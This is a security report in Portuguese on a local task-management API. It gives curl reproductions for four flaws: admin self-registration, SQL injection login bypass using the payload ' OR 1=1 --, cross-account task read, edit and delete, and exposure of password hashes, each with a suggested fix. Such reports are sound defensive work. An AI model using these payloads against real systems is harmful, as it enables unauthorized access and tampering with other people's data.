# Relatório de segurança — API de tarefas

**Repositório GitHub (privado):** [COLE AQUI O LINK DO REPOSITÓRIO]

## Preparação do ambiente

Execute os comandos a partir da pasta `tarefas-api`, em uma cópia limpa do repositório. Configure `ADMIN_SENHA` no arquivo `.env` antes de criar os dados iniciais. A cópia limpa garante que os IDs de exemplo abaixo correspondam aos dados do seed.

```bash
python -m venv .venv
source .venv/bin/activate        # Windows: .venv\Scripts\activate
pip install -r requirements.txt
cp .env.example .env             # configure ADMIN_SENHA no arquivo
python seed.py
uvicorn app.main:app --reload
```

Deixe o servidor rodando em `http://127.0.0.1:8000` enquanto executa as reproduções. Os comandos abaixo devem ser usados somente nessa cópia local.

## 1. Cadastro permite criar administradores

**Severidade: alta — permite obter acesso administrativo sem autorização.** Uma pessoa sem autenticação pode criar uma conta administradora.

**Local:** `app/routes_auth.py:12-37`, rota `POST /auth/cadastro`.

**Reprodução:**

```bash
curl -i -X POST 'http://127.0.0.1:8000/auth/cadastro' \
  -H 'Content-Type: application/json' \
  -d '{"nome":"Teste local","email":"teste-admin@example.test","senha":"LabTeste123!","is_admin":true}'
```

Faça login:

```bash
curl -i -X POST 'http://127.0.0.1:8000/auth/login' \
  -H 'Content-Type: application/json' \
  -d '{"email":"teste-admin@example.test","senha":"LabTeste123!"}'
```

Copie o token retornado e use-o na rota administrativa:

```bash
curl -i 'http://127.0.0.1:8000/admin/usuarios' \
  -H 'Authorization: Bearer TOKEN_ADMINISTRATIVO'
```

O cadastro foi aceito e a rota administrativa respondeu com sucesso.

**Impacto:** criação não autorizada de uma conta com privilégios administrativos.

**Correção sugerida:** remova `is_admin` do modelo público de cadastro e grave sempre `0`. Crie administradores por uma operação separada e autorizada.

## 2. Injeção SQL no login

**Severidade: alta — permite autenticação sem a senha correta.** O e-mail é interpolado na consulta SQL, permitindo alterar a consulta.

**Local:** `app/routes_auth.py:40-55`, rota `POST /auth/login`.

**Reprodução:**

```bash
curl -i -X POST 'http://127.0.0.1:8000/auth/login' \
  -H 'Content-Type: application/json' \
  --data-raw "{\"email\":\"' OR 1=1 -- \",\"senha\":\"qualquer\"}"
```

A aplicação autenticou como administrador e retornou um token.

**Impacto:** acesso a uma conta sem conhecer a senha.

**Correção sugerida:** use parâmetros SQL para o e-mail e o hash da senha, em vez de montar a consulta por interpolação.

## 3. Acesso a tarefas de outras contas

**Severidade: alta — permite ler, alterar e excluir dados de outras contas.** As rotas por ID não confirmam quem é o proprietário da tarefa.

**Local:** `app/routes_tasks.py:20-24` e `49-78`, rotas `GET`, `PUT` e `DELETE /tarefas/{id}`.

Crie uma conta comum:

```bash
curl -i -X POST 'http://127.0.0.1:8000/auth/cadastro' \
  -H 'Content-Type: application/json' \
  -d '{"nome":"Leitor local","email":"leitor-local@example.test","senha":"LeitorLab123!"}'
```

Faça login:

```bash
curl -i -X POST 'http://127.0.0.1:8000/auth/login' \
  -H 'Content-Type: application/json' \
  -d '{"email":"leitor-local@example.test","senha":"LeitorLab123!"}'
```

Copie o token e tente ler uma tarefa de outra conta:

```bash
curl -i 'http://127.0.0.1:8000/tarefas/4' \
  -H 'Authorization: Bearer TOKEN_DE_USUARIO_COMUM'
```

Na cópia limpa preparada pelo seed, a tarefa `4` pertence a outra conta. A leitura retorna `200` e revela os dados da tarefa. Em seguida, tente alterá-la:

```bash
curl -i -X PUT 'http://127.0.0.1:8000/tarefas/4' \
  -H 'Authorization: Bearer TOKEN_DE_USUARIO_COMUM' \
  -H 'Content-Type: application/json' \
  -d '{"titulo":"Alterada por outro usuário","descricao":"Edição sem autorização","prazo":null,"prioridade":"alta","status":"pendente"}'
```

A edição retorna `200`. Por fim, tente excluir a mesma tarefa:

```bash
curl -i -X DELETE 'http://127.0.0.1:8000/tarefas/4' \
  -H 'Authorization: Bearer TOKEN_DE_USUARIO_COMUM'
```

A exclusão retorna `204`. Use uma cópia local descartável: a última requisição apaga a tarefa de exemplo.

**Impacto:** leitura, alteração e exclusão de tarefas de outras pessoas.

**Correção sugerida:** inclua o ID do usuário autenticado em todas as consultas, por exemplo `WHERE id = ? AND usuario_id = ?`, inclusive em `UPDATE` e `DELETE`.

## 4. A rota administrativa expõe hashes de senha

**Severidade: alta — a exposição dos hashes permite tentativas de descoberta de senhas offline.** A resposta administrativa inclui o campo `senha_hash`.

**Local:** `app/routes_auth.py:58-65`, rota `GET /admin/usuarios`.

**Reprodução:** chame a rota com um token administrativo:

```bash
curl -i 'http://127.0.0.1:8000/admin/usuarios' \
  -H 'Authorization: Bearer TOKEN_ADMINISTRATIVO'
```

Você pode usar o token administrativo obtido no achado 1. A resposta contém o campo `senha_hash` para cada usuário. Não copie os valores para este relatório.

**Impacto:** hashes podem ser atacados offline para tentar descobrir senhas.

**Correção sugerida:** não selecione nem retorne `senha_hash`; devolva somente os campos necessários.
